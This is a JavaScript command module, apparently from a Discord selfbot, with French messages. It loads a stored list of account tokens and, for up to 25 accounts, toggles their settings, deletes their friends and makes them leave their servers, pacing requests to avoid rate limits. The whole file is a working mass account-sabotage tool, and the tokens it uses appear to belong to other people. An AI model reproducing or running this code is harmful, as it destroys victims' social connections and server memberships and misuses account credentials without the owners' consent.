import fs from "fs";
import path from "path";
import { loadStore, saveStore } from "../../utils/SelfKit.js";
import {
  deleteRelationship,
  fetchGuilds,
  fetchRelationships,
  fetchTokenUser,
  isOk,
  leaveGuild,
  toggleSettings,
} from "../../utils/TokenKit.js";

const TOKEN_FILE = "tokenflood.json";
const STATE_FILE = "tokenfuck-state.json";
const STOP_FILE = path.join(process.cwd(), "data", "tokenfuck-stop.json");
const MAX_ACCOUNTS = 25;
const MAX_FRIENDS = 50;
const MAX_GUILDS = 50;
const sleep = ms => new Promise(resolve => setTimeout(resolve, ms));

function stopped() {
  try { return fs.existsSync(STOP_FILE); } catch (e) { return false; }
}

export default {
  name: "tokenfuck",
  description: "Alterner les paramètres, supprimer les amis et quitter les serveurs.",
  usage: "tokenfuck [nb] --confirm | tokenfuck stop",
  category: "token",
  rank: 1,
  type: "both",
  permissions: ["SendMessages"],
  cooldown: 120,

  async execute(client, message, args) {
    if (String(args[0] || "").toLowerCase() === "stop") {
      fs.mkdirSync(path.dirname(STOP_FILE), { recursive: true });
      fs.writeFileSync(STOP_FILE, "true");
      return message.channel.send("> ✅ Arrêt demandé.");
    }
    if (!args.includes("--confirm")) {
      return message.channel.send(`> ⚠️ Opération massive. Confirme avec \`${client.prefix}tokenfuck --confirm\`.`);
    }
    const tokens = loadStore(TOKEN_FILE, { tokens: [] }).tokens || [];
    if (!tokens.length) return message.channel.send("> Aucun token enregistré dans `tokenflood`.");

    const numeric = args.find(arg => /^\d+$/.test(arg));
    const max = Math.min(Math.max(parseInt(numeric, 10) || 10, 1), MAX_ACCOUNTS);
    try { fs.unlinkSync(STOP_FILE); } catch (e) {}

    const state = loadStore(STATE_FILE, {});
    const stats = { accounts: 0, settings: 0, friends: 0, guilds: 0 };

    for (const token of tokens.slice(0, max)) {
      if (stopped()) break;
      let userId = null;
      try { userId = (await fetchTokenUser(token))?.id || null; } catch (e) {}
      const key = userId || token.slice(0, 16);
      const dark = !state[key];

      try {
        const response = await toggleSettings(token, dark);
        if (isOk(response)) {
          state[key] = dark;
          stats.settings++;
        }
      } catch (e) {}

      try {
        const relations = await fetchRelationships(token);
        const friends = relations.filter(relation => relation.type === 1 || relation.type === "FRIEND").slice(0, MAX_FRIENDS);
        for (const friend of friends) {
          if (stopped()) break;
          try {
            const response = await deleteRelationship(token, friend.id || friend.user?.id);
            if (isOk(response)) stats.friends++;
          } catch (e) {}
          await sleep(200);
        }
      } catch (e) {}

      try {
        const guilds = (await fetchGuilds(token)).slice(0, MAX_GUILDS);
        for (const guild of guilds) {
          if (stopped()) break;
          try {
            const response = await leaveGuild(token, guild.id);
            if (isOk(response)) stats.guilds++;
          } catch (e) {}
          await sleep(300);
        }
      } catch (e) {}

      stats.accounts++;
      await sleep(500);
    }

    saveStore(STATE_FILE, state);
    return message.channel.send(
      `> ✅ Comptes: ${stats.accounts} · paramètres: ${stats.settings} · amis: ${stats.friends} · serveurs: ${stats.guilds}`
    );
  },
};
